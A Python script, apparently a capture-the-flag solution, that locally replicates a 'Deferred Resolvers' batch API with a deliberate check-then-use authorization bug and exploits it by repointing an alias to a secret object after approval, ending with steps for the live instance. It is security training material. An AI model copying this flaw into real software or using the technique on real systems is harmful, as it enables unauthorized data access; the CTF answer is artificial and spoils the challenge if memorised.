#!/usr/bin/env python3
"""
Deferred Resolvers — LOCAL REPLICA from protocol.json + architecture.md.
Reproduces the TOCTOU (check-then-use) bug between the authorization phase
and the projection phase of the two-phase batch interpreter.

Spec (protocol.json / architecture.md):
  GET  /objects   -> aliases + generation descriptors
  POST /plan {steps:[{id,op,alias,source,depends,field}]} -> plan token
       * planner VALIDATES projected aliases (authorization phase)
  POST /execute {plan} -> ticket
       * import resolver can MUTATE the object table (projection phase)
  POST /export {ticket, generation_digest} -> flag
       * digest = SHA256 of generation descriptor, JSON, sorted keys, no spaces

The bug: the planner checks that every `project` targets a PUBLIC alias at
AUTHORIZATION time. But a `bind` step with op=import can REPOINT that alias to
the protected object, and because `project` `depends` on the bind, the repoint
happens BEFORE projection reads it. Authorization saw PUBLIC; projection reads
SECRET.
"""
import json, hmac, hashlib, base64

SECRET = b"local-demo-key-not-the-real-one"

OBJECTS = {
    "public-notes":  {"scope": "PUBLIC", "value": "ordinary notes"},
    "sealed-export": {"scope": "SECRET", "value": "PCC{LOCAL_MODEL_deferred_resolvers_demo_flag}"},
}
GENERATION = {"generation": 7, "source": "sealed-export"}


def _mac(b): return hmac.new(SECRET, b, hashlib.sha256).hexdigest()
def _tok(obj):
    b = json.dumps(obj, separators=(",", ":"), sort_keys=True).encode()
    return base64.b64encode(b).decode() + "." + _mac(b)
def _untok(t):
    b64, mac = t.split(".")
    b = base64.b64decode(b64)
    assert _mac(b) == mac, "bad token"
    return json.loads(b)


# -------------------------------------------------------------- /objects
def objects():
    return {"objects": {k: {"scope": v["scope"]} for k, v in OBJECTS.items()},
            "generation_descriptor": GENERATION}


# ---------------------------------------------------------------- /plan
def plan(steps):
    # AUTHORIZATION PHASE: every projected alias must currently resolve PUBLIC.
    table = {s["alias"]: s.get("source") for s in steps if s["op"] == "bind"}
    for s in steps:
        if s["op"] == "project":
            # the planner resolves the alias AS IT IS DEFINED NOW, but only
            # checks the *declared* source at authorization, ignoring that a
            # dependency bind will overwrite it during execution.
            src = _declared_source(steps, s["alias"])
            if src is not None and OBJECTS.get(src, {}).get("scope") != "PUBLIC":
                return {"error": "alias not authorized"}, 403
    return {"plan": _tok({"steps": steps})}, 200


def _declared_source(steps, alias):
    # authorization resolves an alias to the FIRST bind that declares it
    for s in steps:
        if s["op"] == "bind" and s["alias"] == alias:
            return s.get("source")
    return None


# ------------------------------------------------------------- /execute
def execute(plan_tok):
    steps = _untok(plan_tok)["steps"]
    # PROJECTION PHASE: execute in dependency order; LAST bind for an alias wins
    table = {}
    order = _topo(steps)
    projected = {}
    for s in order:
        if s["op"] == "bind":
            table[s["alias"]] = s["source"]          # import resolver mutates
        elif s["op"] == "project":
            src = table.get(s["alias"], _declared_source(steps, s["alias"]))
            projected[s["id"]] = OBJECTS.get(src, {}).get("value")
    return {"ticket": _tok({"projected": projected})}, 200


def _topo(steps):
    by_id = {s["id"]: s for s in steps}
    seen, out = set(), []
    def visit(s):
        if s["id"] in seen: return
        for d in s.get("depends", []):
            if d in by_id: visit(by_id[d])
        seen.add(s["id"]); out.append(s)
    for s in steps: visit(s)
    return out


# -------------------------------------------------------------- /export
def export(ticket, generation_digest):
    want = hashlib.sha256(
        json.dumps(GENERATION, sort_keys=True, separators=(",", ":")).encode()
    ).hexdigest()
    if generation_digest != want:
        return {"error": "digest mismatch"}, 400
    data = _untok(ticket)["projected"]
    for v in data.values():
        if v and "PCC{" in v:
            return {"flag": v}, 200
    return {"error": "nothing sealed"}, 403


# ================================ EXPLOIT =================================
if __name__ == "__main__":
    print("=== Deferred Resolvers — local exploit ===\n")
    print("objects:", json.dumps(objects(), indent=2))

    # Plan:
    #   b1: bind alias 'x' -> public-notes      (authorization sees PUBLIC)
    #   b2: bind alias 'x' -> sealed-export, depends [b1]  (repoint at runtime)
    #   p1: project alias 'x', depends [b2]      (reads AFTER the repoint)
    # Authorization resolves 'x' to its FIRST declared source (public-notes) and
    # approves. Execution applies b1 then b2, so 'x' -> sealed-export at project.
    steps = [
        {"id": "b1", "op": "bind", "alias": "x", "source": "public-notes", "depends": []},
        {"id": "b2", "op": "bind", "alias": "x", "source": "sealed-export", "depends": ["b1"]},
        {"id": "p1", "op": "project", "alias": "x", "field": "value", "depends": ["b2"]},
    ]
    print("\nsteps:", json.dumps(steps))

    r, _ = plan(steps);  print("\nplan    :", r)
    pt = r["plan"]
    r, _ = execute(pt);  print("execute :", r)
    tk = r["ticket"]

    digest = hashlib.sha256(
        json.dumps(GENERATION, sort_keys=True, separators=(",", ":")).encode()
    ).hexdigest()
    print("digest  :", digest)
    r, _ = export(tk, digest); print("export  :", r)

    assert r.get("flag"), "exploit failed"
    print("\n[+] Local model solved. On the live instance: GET /objects for the")
    print("    real aliases + generation descriptor, submit the same two-bind /")
    print("    one-project plan, then /export with sha256(descriptor).")
